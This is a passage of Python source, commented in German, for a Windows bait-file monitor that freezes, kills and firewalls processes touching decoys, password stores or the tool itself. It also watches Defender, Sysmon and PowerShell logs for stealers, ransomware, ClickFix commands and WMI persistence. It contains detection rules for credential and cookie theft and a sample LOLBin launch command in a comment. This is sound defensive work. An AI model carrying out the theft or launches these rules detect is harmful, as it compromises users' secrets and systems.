    """Abonniert Security-Ereignisse live und friert jeden ein, der einen Koeder anfasst."""
    # 4656 = Zugriff angefragt (auch VERWEIGERT), 4663 = Zugriff erfolgt, 4719 = Audit geaendert, 1102 = Log geloescht
    IDS = "EventID=4656 or EventID=4663 or EventID=4719 or EventID=1102"
    QUERY = f"*[System[({IDS})]]"
    # Sysmon (optional): 1 = Prozessstart (ClickFix), 9 = Festplatte roh gelesen, 10 = Zugriff auf den
    # BaitGuard-Prozess, 20 = WMI-Autostart, 22 = DNS-Abfrage (Telegram/Discord/Upload-Seiten),
    # 11/26 = Datei angelegt/geloescht in Dokumente & Co. (Ransomware-Verhalten)
    SYSMON_IDS = "EventID=1 or EventID=9 or EventID=10 or EventID=11 or EventID=20 or EventID=22 or EventID=26"
    SYSMON_QUERY = f"*[System[({SYSMON_IDS})]]"
    # Defender: 1116 Schadsoftware gefunden, 5001 Echtzeitschutz aus, 5007 Einstellung/Ausnahme geaendert,
    # 5010/5012 Scan aus, 5013 Manipulationsschutz hat einen Abschalt-Versuch blockiert, 1015 verdaechtiges
    # Verhalten, 1117 entfernt, 1118/1119 Entfernen fehlgeschlagen, 1121 Angriffsflaechen-Regel hat blockiert
    DEFENDER_IDS = ("EventID=1116 or EventID=5001 or EventID=5007 or EventID=5010 or EventID=5012 or EventID=5013"
                    " or EventID=1015 or EventID=1117 or EventID=1118 or EventID=1119 or EventID=1121")

    def __init__(self, out_queue):
        self.q = out_queue
        self.own_pid = os.getpid()
        self.seen = {}
        self.replay_after = None  # Nachmelden: alles bis hierhin wurde schon live gemeldet
        self.planned_stop = False  # zuletzt geplant beendet (Setup/Update/Nutzer): dessen Prozesszugriff nicht nachmelden
        self.paths, self.ids = set(), set()
        self.sub = self.sysmon_sub = self.defender_sub = self.ps_sub = None
        self.sysmon_alive = True
        self.broken = False
        self.raw_logged = set()  # Programme, deren Festplatten-Rohzugriff schon mitgeschrieben ist
        self.counts, self.counts_t = {}, time.time()  # Ereignisse je Art: zeigt im Protokoll, was CPU kostet
        self.stores = []  # [(pfad_klein, name)] echte Passwort-Speicher mit Lese-Ueberwachung
        self.once = {}  # Schluessel -> Zeit: nur einmal melden (pro PID, Pfad, Domain ...)
        self.ps_parts = {}  # ScriptBlockId -> {Teilnummer: Text}: lange Skripte kommen in Teilen
        self.ransom = {}  # pid -> Zeitpunkte verdaechtiger Datei-Aenderungen

    def update(self, state):
        paths = {s["path"].lower() for s in state} | {s["root"].lower() for s in state if s.get("root")}
        ids = {tuple(i) for s in state for i in s.get("ids", [])}
        self.paths, self.ids = paths, ids  # neue Objekte zuweisen: der Callback-Thread liest parallel

    def is_bait(self, object_name):
        if not object_name:
            return False
        if object_name.lower() in self.paths:
            return True
        return file_ident(object_name) in self.ids  # verschoben, Hardlink, Schattenkopie

    def start(self):
        import win32evtlog
        self.sub = win32evtlog.EvtSubscribe("Security", win32evtlog.EvtSubscribeToFutureEvents,
                                            Query=self.QUERY, Callback=self._on_event)
        try:
            self.sysmon_sub = win32evtlog.EvtSubscribe(SYSMON_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                       Query=self.SYSMON_QUERY, Callback=self._on_event)
        except Exception:
            self.sysmon_sub = None  # Sysmon nicht installiert
        try:
            self.defender_sub = win32evtlog.EvtSubscribe(DEFENDER_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                         Query=f"*[System[({self.DEFENDER_IDS})]]",
                                                         Callback=self._on_event)
        except Exception:
            self.defender_sub = None  # anderer Virenscanner statt Defender
        try:
            self.ps_sub = win32evtlog.EvtSubscribe(PS_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                   Query="*[System[(EventID=4104)]]", Callback=self._on_event)
        except Exception:
            self.ps_sub = None

    def replay_since(self, since):
        """Zugriffe nachmelden, die passiert sind, waehrend BaitGuard nicht lief."""
        import win32evtlog
        self.replay_after = since
        when = f"TimeCreated[@SystemTime>='{utc_stamp(since)}']"
        for channel, ids in (("Security", self.IDS), (SYSMON_CHANNEL, self.SYSMON_IDS),
                             (DEFENDER_CHANNEL, self.DEFENDER_IDS), (PS_CHANNEL, "EventID=4104")):
            try:
                h = win32evtlog.EvtQuery(channel, win32evtlog.EvtQueryChannelPath, f"*[System[({ids}) and {when}]]")
            except Exception:
                continue
            while True:
                batch = win32evtlog.EvtNext(h, 50)
                if not batch:
                    break
                for evt in batch:
                    try:
                        self._process(win32evtlog.EvtRender(evt, win32evtlog.EvtRenderEventXml), live=False)
                    except Exception as e:  # ein kaputtes Ereignis darf das Nachmelden nicht abbrechen
                        log(f"Fehler beim Nachmelden: {e!r}")

    def _on_event(self, action, _ctx, evt):
        import win32evtlog
        if action == win32evtlog.EvtSubscribeActionError:
            self.broken = True  # guard_loop abonniert neu
            return
        if action != win32evtlog.EvtSubscribeActionDeliver:
            return
        try:
            self._process(win32evtlog.EvtRender(evt, win32evtlog.EvtRenderEventXml), live=True)
        except Exception as e:  # Callback darf nie sterben, sonst endet die Ueberwachung
            log(f"Fehler im Ereignis-Handler: {e!r}")

    def _process(self, xml_text, live):
        ev = parse_event(xml_text)
        k = f'{ev["provider"].split("-")[-1]} {ev["id"]}'
        self.counts[k] = self.counts.get(k, 0) + 1
        if time.time() - self.counts_t > 600:
            top = sorted(self.counts.items(), key=lambda x: -x[1])[:6]
            log("Ereignisse (10 min): " + ", ".join(f"{n} x {k}" for k, n in top))
            self.counts, self.counts_t = {}, time.time()
        if not live and self.replay_after and ev["time"] and ev["time"] <= self.replay_after:
            return  # schon live gemeldet (Abfrage rundet auf ganze Sekunden ab)
        if ev["provider"] == DEFENDER_PROVIDER:
            problem = defender_problem(ev)
            # 1121 meldet dieselbe blockierte Datei oft im Sekundentakt
            if problem and (ev["id"] != 1121 or self._once(("1121", ev["data"].get("Path", "").lower()), 3600)):
                self.report("Windows Defender", problem, alarm=ev["id"] not in (1117, 1121))
            return
        if ev["provider"] == "Microsoft-Windows-PowerShell":
            if ev["id"] == 4104 and SETTINGS["guard_powershell"]:
                self._ps_block(ev, xml_text, live)
            return
        if ev["id"] == 4719 and FILE_SYSTEM_AUDIT.lower() in xml_text.lower():
            if own_audit_change(ev["time"]):
                return  # BaitGuard hat die Ueberwachung selbst eingeschaltet
            self.report("Windows-Dateiueberwachung", "wurde geaendert (evtl. abgeschaltet)")
            return
        if ev["id"] == 1102:
            self.report("Windows-Sicherheitsprotokoll", "wurde geloescht - jemand verwischt Spuren")
            return
        if ev["provider"] == "Microsoft-Windows-Sysmon":
            self._sysmon(ev, live)
            return
        if ev["id"] in (4656, 4663):
            store = store_hit(ev["object"], self.stores)
            if store:  # vor is_bait: Browser lesen staendig, file_ident pro Ereignis waere teuer
                if ev["id"] == 4663 and SETTINGS["guard_stores"]:
                    self._store_read(ev, store, live)
                return
        if ev["id"] not in (4656, 4663) or not self.is_bait(ev["object"]):
            return
        what = access_text(ev["mask"], ev["failed"])
        self._act(ev, what, live)

    def _sysmon(self, ev, live):
        proc = ev["process"].lower()
        # Installierte Programme (Program Files, nur Admins schreiben dort) lesen SMART-Daten roh (L-Connect,
        # HWiNFO) oder haengen sich in alle Prozesse (Windhawk). Koeder-Zugriffe werden trotzdem eingefroren.
        # Sonst nur signierte: manche Installer lassen Unterordner fuer alle beschreibbar. Ereignis 10 (Zugriff auf
        # BaitGuard) bleibt frei: ohne Admin-Rechte bekommt dort ohnehin niemand Zugriff, Overlays/Injektoren schon.
        if ev["id"] != 1 and proc.startswith(ADMIN_PREFIXES) and (ev["id"] == 10 or proc.startswith(WIN_PREFIX) or is_signed(ev["process"])):
            return  # Prozessstart trotzdem pruefen: pwsh.exe liegt in Program Files
        if ev["id"] in (11, 26):
            self._ransom(ev, live)
            return
        if ev["id"] == 9:
            # Rohzugriff nur mitschreiben, nie einfrieren: Windows (SearchHost, WmiPrvSE) und Spiele-Anti-Cheat
            # (Roblox, EasyAntiCheat) tun das staendig. Passwort-Diebe lesen Dateien normal -> Koeder greifen.
            if live and proc not in self.raw_logged:
                self.raw_logged.add(proc)
                log(f"Info: {ev['process']} liest die Festplatte roh ({ev['data'].get('Device')})")
        elif ev["id"] == 10:
            if not live and self.planned_stop:
                return  # Setup/Update hat das alte BaitGuard beendet (clean_exit liegt im Admin-Ordner)
            if not int(ev["data"].get("GrantedAccess") or "0", 0) & DANGEROUS_PROC_ACCESS:
                return
            if in_system_dir(proc):
                return  # csrss, svchost (UAC-Dienst), lsass oeffnen jeden neuen Prozess mit vollen Rechten
            if classify(ev["process"], ev["pid"], self.own_pid) == "signed":
                return  # Anti-Cheat (Roblox, EAC) und Overlays oeffnen alle Prozesse - kein Alarm
            if is_updater(ev["pid"], ev["process"]):
                return  # eigener Updater beendet die alte Version
            ev["object"] = "BaitGuard"
            self._act(ev, "versucht BaitGuard zu beenden/anzuhalten/zu manipulieren", live)
        elif ev["id"] == 1:
            cmd = ev["data"].get("CommandLine", "")
            if clickfix_match(ev["process"], ev["data"].get("ParentImage", ""), cmd) and self._once(("cmd", ev["pid"])):
                ev["object"] = cmd[:300]
                self._act(ev, "Verdaechtiger Befehl aus Ausfuehren-Dialog/Explorer (ClickFix?)", live)
        elif ev["id"] == 20:
            d = ev["data"]
            dest = d.get("Destination", "")
            target = command_target(dest)
            if (d.get("Type", "").lower() in ("command line", "script") and d.get("Operation", "").lower() == "created"
                    and not trusted_target(target)):
                self.report("WMI", f"Versteckter Autostart ueber WMI angelegt: {dest[:300]}")
                threading.Thread(target=lambda: defender_scan(target) and self.report(
                    target, "(WMI-Autostart) ist Schadsoftware - Defender hat sie entfernt"), daemon=True).start()
            else:
                self.report("WMI", f"Ereignis-Verbraucher {d.get('Operation', '')}: {d.get('Name', '')} "
                                   f"({d.get('Type', '')}) {dest[:200]}", alarm=False)
        elif ev["id"] == 22 and SETTINGS["guard_dns"]:
            domain = ev["data"].get("QueryName", "")
            dl = domain.lower().rstrip(".")
            # DNS allein ist ein schwaches Signal (Launcher/Mods laden von Discord-CDN, Paste-Diensten):
            # nie einfrieren, Discord nur protokollieren; "<unknown process>" kann eine wiederverwendete PID sein
            bad = (not proc.startswith("<") and not os.path.basename(proc).startswith("python")
                   and os.path.basename(proc) not in SCRIPT_HOSTS and not in_system_dir(proc)
                   and not any(dl == s or dl.endswith("." + s) for s in IP_LOOKUP + ("discord.com", "discordapp.com"))
                   and classify(ev["process"], ev["pid"], self.own_pid) == "freeze")
            if bad:
                if self._once(("dns", ev["pid"])):
                    self.report(f"{ev['process']} (PID {ev['pid']})", f"kontaktiert {domain} - typischer Versandweg "
                                "von Datendieben. NICHT eingefroren. Kennst du das Programm nicht: beenden und PC scannen")
            elif self._once(("dns", proc, dl)):
                log(f"Info: {ev['process']} (PID {ev['pid']}) fragt {domain} ab")

    def _ransom(self, ev, live):
        """Viele Dokumente in kurzer Zeit geloescht oder als "name.docx.xyz" neu angelegt -> einfrieren."""
        if not live or not SETTINGS["guard_ransom"]:
            return
        path = ev["data"].get("TargetFilename", "")
        if not ransom_hit(path, ev["id"]) or classify(ev["process"], ev["pid"], self.own_pid) != "freeze":
            return
        now = time.time()
        times = [t for t in self.ransom.get(ev["pid"], []) if now - t < RANSOM_WINDOW] + [now]
        self.ransom[ev["pid"]] = times
        if len(self.ransom) > 200:  # nicht endlos wachsen
            self.ransom = {k: v for k, v in self.ransom.items() if now - v[-1] < RANSOM_WINDOW}
        if len(times) >= RANSOM_LIMIT:
            self.ransom.pop(ev["pid"], None)
            ev["object"] = os.path.dirname(path)
            self._act(ev, f"veraendert/loescht viele Dateien in kurzer Zeit ({len(times)} in {RANSOM_WINDOW} s) "
                          "- Ransomware?", live)

    def _store_read(self, ev, store, live):
        """Lesezugriff auf einen echten Passwort-/Cookie-Speicher (nicht Koeder)."""
        proc = ev["process"].lower()
        name = os.path.basename(proc)
        if name in SCRIPT_HOSTS:
            if classify(ev["process"], ev["pid"], self.own_pid) == "freeze" and self._once(("store", ev["pid"])):
                # nicht einfrieren: koennte dein eigenes Skript sein (Bot, Claude Code)
                self.report(f"{name} (PID {ev['pid']})", f"liest echte Passwoerter/Cookies von {store} - NICHT "
                            "eingefroren (Skript-Programm). Warst du es nicht: Programm beenden und PC scannen")
            return
        # Windows-Dienste und installierte Programme (nur Admins schreiben dort) duerfen; Diebe laufen aus dem Benutzerordner
        # (signierter Lader + fremde DLL: signiert reicht dort nur fuers eigene Programm; Fishstrap liest das Roblox-Cookie)
        decision = classify(ev["process"], ev["pid"], self.own_pid)
        local = os.environ.get("LOCALAPPDATA", "").lower()
        if (decision in ("ignore", "alert") or decision == "signed" and name in STORE_OWNERS.get(store, ())
                or in_system_dir(proc) or proc.startswith(ADMIN_PREFIXES) and (decision == "signed" or proc.startswith(WIN_PREFIX))
                or store == "Roblox" and proc in {os.path.join(local, "fishstrap", "fishstrap.exe"),
                                                  os.path.join(local, "bloxstrap", "bloxstrap.exe")}):
            if self._once(("storelog", proc, store, datetime.date.today())):
                log(f"Info: {ev['process']} liest {store} (erlaubt)")
            return
        if self._once(("store", ev["pid"])):
            self._act(ev, f"liest echte Passwoerter/Cookies von {store}", live)

    def _ps_block(self, ev, xml_text, live):
        """PowerShell-Skriptblock (4104): lange Skripte kommen in Teilen, erst vollstaendig pruefen."""
        d = ev["data"]
        bid, total = d.get("ScriptBlockId", ""), int(d.get("MessageTotal") or 1)
        text = d.get("ScriptBlockText", "")
        # shortcut: Riesen-Skripte (>100 Teile) nur teilweise geprueft, Speicher bleibt klein
        if 1 < total <= 100:
            parts = self.ps_parts.setdefault(bid, {})
            parts[int(d.get("MessageNumber") or 1)] = text
            if len(self.ps_parts) > 50:
                self.ps_parts.pop(next(iter(self.ps_parts)))
            if len(parts) < total:
                return
            text = "".join(parts[k] for k in sorted(parts))
            self.ps_parts.pop(bid, None)
        if not ps_stealer_match(text):
            return
        m = re.search(r"<Execution ProcessID=['\"](\d+)", xml_text)
        pid = int(m.group(1)) if m else 0
        if not self._once(("ps", pid)):
            return
        exe = ""
        if live and pid:
            try:
                import psutil
                exe = psutil.Process(pid).exe()
            except Exception:
                pass
        ev.update(pid=pid, process=exe or "powershell.exe", object="PowerShell-Skript")
        if not pid:
            self.report("PowerShell-Skript", "stiehlt Passwoerter/Cookies und sendet sie ins Internet")
            return
        self._act(ev, "PowerShell-Skript stiehlt Passwoerter/Cookies und sendet sie ins Internet", live)

    def _once(self, key, ttl=None):
        """Erstes Mal (bzw. erstes Mal seit ttl Sekunden) fuer diesen Schluessel?"""
        now = time.time()
        last = self.once.get(key)
        if last is not None and (ttl is None or now - last < ttl):
            return False
        if len(self.once) > 5000:  # nicht endlos wachsen
            self.once = {}
        self.once[key] = now
        return True

    @staticmethod
    def _block_net(pid, exe):
        if block_internet(exe):
            FW_BLOCKED[pid] = exe
        else:
            log(f"Internet-Sperre fuer {exe} fehlgeschlagen")

    def _act(self, ev, what, live):
        decision = classify(ev["process"], ev["pid"], self.own_pid)
        if decision == "ignore":
            return
        if decision == "signed" and is_allowed(ev["process"]):  # nur verifizierte Apps, nie einfrierbare
            if self._once(("allowed", ev["process"].lower(), what), ttl=3600):
                log(f"Info: {ev['process']} hat {ev['object']} {what} (immer erlaubt)")
            return
        ev["allowable"] = decision == "signed" and live
        now = datetime.datetime.now(datetime.timezone.utc)
        key = (ev["pid"], what)
        last = self.seen.get(key)
        if live and last and (now - last).total_seconds() < 10:
            return  # ein Programm greift meist mehrfach zu: nur einmal melden
        self.seen[key] = now
        if len(self.seen) > 1000:  # nicht endlos wachsen
            self.seen = {k: v for k, v in self.seen.items() if (now - v).total_seconds() < 60}
        if not live:
            action = "nachgemeldet (BaitGuard lief nicht)"
        elif decision == "freeze" and SETTINGS["reaction"] == "warn":
            action = "nur gewarnt (Einstellung)"
        elif decision == "freeze" and SETTINGS["reaction"] == "kill":
            starters = droppers(ev["pid"], self.own_pid)  # vor dem Beenden: danach ist der Elternteil nicht mehr ablesbar
            DROPPERS[ev["pid"]] = [d for d, _ in starters]
            kill_tree(ev["pid"])
            action = "BEENDET" + "".join(f" + Starter beendet: {os.path.basename(x)}" for _, x in starters)
            for exe in [ev["process"]] + [x for _, x in starters]:
                threading.Thread(target=after_kill, args=(self, exe), daemon=True).start()
        elif decision == "freeze":
            action = freeze(ev["pid"])
            if action == "EINGEFROREN" and SETTINGS["block_internet"] and fw_blockable(ev["process"]):
                # netsh braucht ~0,3 s: im Hintergrund, sonst wartet bei vielen Angreifern jeder auf den vorigen
                threading.Thread(target=self._block_net, args=(ev["pid"], ev["process"]), daemon=True).start()
                action += " + Internet gesperrt"
            if action.startswith("EINGEFROREN"):
                threading.Thread(target=scan_offender, args=(self, ev["pid"], ev["process"]), daemon=True).start()
                for d, exe in droppers(ev["pid"], self.own_pid):
                    if freeze(d) == "EINGEFROREN":
                        DROPPERS.setdefault(ev["pid"], []).append(d)
                        action += f" + Starter eingefroren: {os.path.basename(exe)}"
                        log(f"Starter von PID {ev['pid']} mit eingefroren: {exe} (PID {d})")
                        threading.Thread(target=scan_offender, args=(self, d, exe), daemon=True).start()
        elif os.path.basename(ev["process"].lower()) == "explorer.exe" and ev["mask"] & READ_DATA:
            # Explorer selbst liest keine Dateiinhalte -> vermutlich eingeschleuster Code.
            # Einfrieren wuerde den Desktop lahmlegen; Neustart wirft den Fremdcode raus.
            threading.Thread(target=restart_explorer, args=(ev["pid"],), daemon=True).start()
            action = "Explorer neu gestartet (Fremdcode entfernt)"
        elif decision == "signed":
            action = "nur gewarnt (verifizierte App)"
        else:
            action = "nur gewarnt (Systemprozess)"
        reaction = (now - ev["time"]).total_seconds() if live and ev["time"] else None
        ev.update(what=what, action=action, reaction=reaction, frozen=action.startswith("EINGEFROREN"))
        log(f"{action}: {ev['process']} (PID {ev['pid']}) hat {ev['object']} {what}"
            + (f" - Reaktion {reaction:.2f} s" if reaction is not None else ""))
        self.q.put(ev)
        if live and ev["time"]:
            try:
                mark_seen(ev["time"])  # sonst meldet ein Neustart kurz danach denselben Zugriff noch mal
            except OSError:
                pass

    def report(self, obj, what, alarm=True):
        """Meldung ohne einfrierbaren Prozess. alarm=False: nur Info (Schild bleibt gruen)."""
        if not alarm and not SETTINGS["log_info"]:
            return
        log(f"{'MANIPULATION' if alarm else 'INFO'}: {obj} {what}")
        self.q.put({"object": obj, "what": what, "process": "", "pid": 0,
                    "action": "Manipulation" if alarm else "Info", "reaction": None, "frozen": False,
                    "alarm": alarm})


def own_audit_change(t):
    """Stammt ein 4719 (Audit geaendert) von BaitGuard selbst? Zeitfenster um das eigene Setzen."""
    return t is not None and any(-5 <= (t - c).total_seconds() <= 60 for c in OWN_AUDIT_CHANGES)


def defender_problem(ev):
    """Defender-Ereignis -> Warntext, oder None wenn harmlos."""
    d, i = ev["data"], ev["id"]
    threat, where = d.get("Threat Name") or "?", d.get("Path") or "?"
    if i == 1116:
        return f"hat Schadsoftware gefunden: {threat} in {where}"
    if i in (1118, 1119):
        return f"konnte {threat} in {where} NICHT entfernen - PC neu starten und Offline-Scan"
    if i == 1015:
        return f"hat verdaechtiges Verhalten erkannt: {threat} in {where}"
    if i == 1117:
        return f"hat Schadsoftware entfernt/blockiert: {threat} in {where}"
    if i == 1121:
        return f"hat eine verdaechtige Aktion blockiert (Angriffsflaechen-Regel): {where}"
    if i == 5001:
        return "Echtzeitschutz wurde AUSGESCHALTET (wenn du es nicht warst: Angriff!)"
    if i in (5010, 5012):
        return "Virensuche wurde ausgeschaltet"
    if i == 5013:
        return "Manipulationsschutz hat einen Versuch blockiert, Defender abzuschalten"
    if i == 5007:
        new = d.get("New Value") or ""
        marker = "\\Exclusions\\"
        if marker.lower() in new.lower():
            where = new[new.lower().index(marker.lower()) + len(marker):]
            return f"neue Ausnahme - dort sucht Defender nicht mehr nach Viren: {where}"
        if re.search(r"\\disable\w* = 0x1\b", new, re.I):
            return f"Schutzfunktion abgeschaltet: {new}"
    return None


def defender_scan(path=None):
    """Datei (ohne Pfad: Schnellscan des PCs) mit Defender pruefen. Defender stellt Funde unter
    Quarantaene. True = Schadsoftware gefunden, False = sauber, None = nicht moeglich."""
    if path is not None:  # relative Namen nie dem Arbeitsordner ueberlassen (BaitGuard laeuft in System32)
        path = next((c for c in target_candidates(path) if os.path.isfile(c)), None)
        if path is None:
            return None
    if not os.path.isfile(MPCMDRUN):
        return None
    args = ["-Scan", "-ScanType", "3", "-File", path] if path else ["-Scan", "-ScanType", "1"]
    try:
        r = subprocess.run([MPCMDRUN] + args, capture_output=True, timeout=120 if path else 3600,
                           creationflags=subprocess.CREATE_NO_WINDOW)
    except (OSError, subprocess.TimeoutExpired):
        return None
    if b"CmdTool: Failed" in r.stdout + r.stderr:  # Exit 2 heisst auch "Fehler" (z. B. Datei nicht gefunden)
        return None
    return {0: False, 2: True}.get(r.returncode)


def scan_offender(watcher, pid, exe):
    """Eingefrorenes Programm von Defender pruefen lassen. Bestaetigte Schadsoftware wird beendet."""
    if defender_scan(exe):
        try:
            kill_tree(pid)
        except Exception:
            pass
        watcher.report(f"{os.path.basename(exe)} (PID {pid})",
                       "von Defender als Schadsoftware bestaetigt - beendet und in Quarantaene")


def after_kill(watcher, exe):
    """Beendetes Programm wegsperren und von Defender pruefen lassen."""
    try:
        dest = quarantine_file(exe)
    except OSError as e:
        dest = None
        log(f"Quarantaene fehlgeschlagen: {exe}: {e!r}")
    if defender_scan(dest or exe):
        watcher.report(os.path.basename(exe), "von Defender als Schadsoftware bestaetigt - beendet und in Quarantaene")


FW_PREFIX = "BaitGuard-Sperre "
FW_BLOCKED = {}  # pid -> exe, damit "Das war ich - fortsetzen" die Sperre wieder aufhebt


def fw_blockable(exe):
    """Die Sperre gilt fuer die ganze Programmdatei und bleibt nach dem Beenden: bei PowerShell, Python, tar ...
    wuerde sie jedes andere Skript mit sperren. Die werden nur eingefroren (eingefroren sendet nichts)."""
    return os.path.basename((exe or "").lower()) not in SCRIPT_HOSTS


def block_internet(exe):
    """Windows-Firewall-Regel: dieses Programm darf nichts mehr senden oder empfangen
    (falls es doch etwas erbeutet hat, kommt es nicht raus). Bleibt auch nach 'Beenden' bestehen."""
    if not exe or not os.path.isfile(exe):
        return False
    unblock_internet(exe)  # keine doppelten Regeln
    ok = True
    for direction in ("out", "in"):
        r = subprocess.run([sysexe("netsh.exe"), "advfirewall", "firewall", "add", "rule", f"name={FW_PREFIX}{exe}",
                            f"dir={direction}", "action=block", f"program={exe}", "enable=yes"],
                           capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
        ok = ok and r.returncode == 0
    return ok


def unblock_internet(exe=None):
    """Eine Sperre aufheben, oder ohne exe alle BaitGuard-Sperren."""
    if exe:
        subprocess.run([sysexe("netsh.exe"), "advfirewall", "firewall", "delete", "rule", f"name={FW_PREFIX}{exe}"],
                       capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
    else:
        powershell(f"Get-NetFirewallRule -DisplayName '{FW_PREFIX}*' -ErrorAction SilentlyContinue | Remove-NetFirewallRule",
                   ("NetSecurity",), capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)


def restart_explorer(pid):
    import psutil
    try:
        psutil.Process(pid).kill()
    except psutil.Error as e:
        log(f"Explorer-Neustart fehlgeschlagen: {e}")
        return
    time.sleep(4)  # Windows startet den Explorer normalerweise selbst neu
    if not any((p.info["name"] or "").lower() == "explorer.exe" for p in psutil.process_iter(["name"])):
        # ohne Admin-Rechte starten, sonst liefe der Desktop mit Admin-Rechten
        subprocess.Popen([sysexe("runas.exe"), "/trustlevel:0x20000", os.path.join(os.environ["SystemRoot"], "explorer.exe")],
                         creationflags=subprocess.CREATE_NO_WINDOW)


def _tree(pid):
    """Prozess + alle Kindprozesse (Malware startet oft Helfer, die sonst weiterlaufen)."""
    import psutil
    p = psutil.Process(pid)
    return p, p.children(recursive=True)


def windows_host(exe):
    """Windows-eigener Dienst/Host (WmiPrvSE, svchost, taskhostw ...)? Nie als Starter einfrieren: eingefrorenes
    WmiPrvSE legte ganz WMI lahm (Setup, Aufgabenplanung hingen). Skript-Hosts wie cmd/powershell bleiben einfrierbar."""
    win = os.path.normcase(os.environ.get("SystemRoot", "C:\\Windows")) + os.sep
    return os.path.normcase(exe).startswith(win) and os.path.basename(exe).lower() not in SCRIPT_HOSTS


def droppers(pid, own_pid, depth=8):
    """Wer hat den Taeter gestartet? Nachlader/Dropper starten die Malware sonst einfach neu. Liefert die
    Eltern-Prozesse [(pid, exe)], solange sie selbst einfrierbar sind (unsigniert/Skript). Explorer,
    Systemprozesse und verifizierte Apps (Steam, Browser ...) beenden die Kette."""
    import psutil
    out = []
    try:
        p = psutil.Process(pid)
        for _ in range(depth):
            par = p.parent()
            if par is None or par.create_time() > p.create_time():  # PID neu vergeben: nicht der echte Elternteil
                break
            exe = par.exe()
            if windows_host(exe) or classify(exe, par.pid, own_pid) != "freeze":
                break
            out.append((par.pid, exe))
            p = par
    except psutil.Error:
        pass
    return out


def freeze(pid):
    import psutil
    try:
        p, kids = _tree(pid)
        if FROZEN.get(pid) == p.create_time():
            return "EINGEFROREN"  # schon angehalten: doppeltes Anhalten wuerde "Fortsetzen" blockieren
        for c in kids:
            try:
                c.suspend()
            except psutil.Error:
                pass
        p.suspend()  # Fehler hier = nicht eingefroren, nicht verschweigen
        FROZEN[pid] = p.create_time()
        FROZEN_THREADS[pid] = {t.id for t in p.threads()}
        return "EINGEFROREN"
    except psutil.NoSuchProcess:
        return "Programm war schon beendet"  # kurzer Zugriff, Programm weg, bevor wir es anhalten konnten
    except psutil.Error as e:
        return f"Einfrieren fehlgeschlagen: {e}"


def resume_tree(pid):
    import psutil
    for d in DROPPERS.pop(pid, []):
        resume_tree(d)
    FROZEN.pop(pid, None)  # zuerst austragen, sonst haelt der Waechter das Auftauen fuer einen Angriff
    try:
        p, kids = _tree(pid)
    except psutil.NoSuchProcess:
        return  # schon beendet: nichts aufzutauen, Internet-Sperre ist trotzdem aufgehoben
    for c in [p] + kids:
        try:
            c.resume()
        except psutil.Error:
            pass


def kill_tree(pid):
    import psutil
    for d in DROPPERS.pop(pid, []):
        kill_tree(d)
    FROZEN.pop(pid, None)
    try:
        p, kids = _tree(pid)
    except psutil.NoSuchProcess:
        return  # schon beendet
    for c in kids + [p]:
        try:
            c.kill()
        except psutil.Error:
            pass


def frozen_watch(watcher):
    """Jede Sekunde: taut ein anderer Prozess (z. B. ein Helfer der Malware) einen eingefrorenen
    Prozess wieder auf, wird er sofort beendet. Neue Threads (z. B. von aussen eingeschleust) werden
    hier angehalten; 4x pro Sekunde, damit sie hoechstens kurz laufen. Kosten nur, solange etwas eingefroren ist."""
    import psutil
    while not STOPPING.is_set():
        time.sleep(0.25)
        for pid, ctime in list(FROZEN.items()):
            try:
                p = psutil.Process(pid)
                if p.create_time() != ctime:
                    FROZEN.pop(pid, None)
                elif p.status() != psutil.STATUS_STOPPED and pid in FROZEN and thawed(p, FROZEN_THREADS.get(pid, set())):
                    name = p.name()
                    kill_tree(pid)
                    watcher.report(f"{name} (PID {pid})", "wurde von aussen wieder aufgetaut - sofort beendet")
            except psutil.NoSuchProcess:
                FROZEN.pop(pid, None)
            except psutil.Error:
                pass


def thawed(p, original):
    """Wurde ein beim Einfrieren vorhandener Thread fortgesetzt? Neue Threads legt Windows selbst an
    (Thread-Pool, ~30 s nach dem Einfrieren) - die werden still mit angehalten, das ist kein Angriff."""
    k32 = ctypes.windll.kernel32
    resumed = False
    for t in p.threads():
        h = k32.OpenThread(0x0002, False, t.id)  # THREAD_SUSPEND_RESUME
        if not h:
            continue
        try:
            prev = k32.SuspendThread(h)
            if prev == 0 and t.id in original:
                resumed = True  # lief wieder: jemand hat aufgetaut
            elif prev not in (0, 0xFFFFFFFF):
                k32.ResumeThread(h)  # war schon angehalten: Zaehler zurueck
            # prev == 0 bei neuem Thread: bleibt angehalten (Zaehler 1 wie alle anderen)
        finally:
            k32.CloseHandle(h)
    return resumed


# ---------------------------------------------------------------- Autostart-Waechter
# Fast jede Schadsoftware traegt sich irgendwo ein, um nach dem Neustart wieder zu laufen.

RUN_KEYS = ("Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
            "Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run",
            "Software\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run",
            "Software\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\RunOnce")
TASKS_DIR = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), "System32", "Tasks")
HOSTS = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), "System32", "drivers", "etc", "hosts")
_TASK_CACHE = {}  # Pfad -> (mtime, Befehl)
# Orte, die Windows selbst mit katalog-signierten System32-Dateien belegt (sonst Fehlalarm nach jedem Update)
SYSTEM_SLOTS = ("\\Winlogon\\", "\\Control\\Lsa\\", "\\Windows\\AppInit_DLLs")


def system_slot(key, val):
    """Reicht hier eine Datei in System32? Nur HKLM (HKCU-Winlogon schreibt jeder) und ohne Argumente
    (sonst startet ein LOLBin wie "pcalua.exe -a boese.exe" Fremdcode)."""
    return (key.startswith("HKLM\\") and any(s in key for s in SYSTEM_SLOTS)
            and command_target(val) == (val or "").strip().strip('"'))


def command_target(cmd):
    """Startbefehl -> Pfad der gestarteten Datei (zum Scannen)."""
    cmd = os.path.expandvars(cmd or "").strip()
    if cmd.lower().startswith("\\??\\"):
        cmd = cmd[4:]
    if cmd.lower().startswith("\\systemroot\\"):
        cmd = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), cmd[12:])
    if os.path.isfile(cmd):  # Treiber ohne Endung, Pfad mit Leerzeichen (z. B. CPUID-SDK von NZXT CAM)
        return cmd
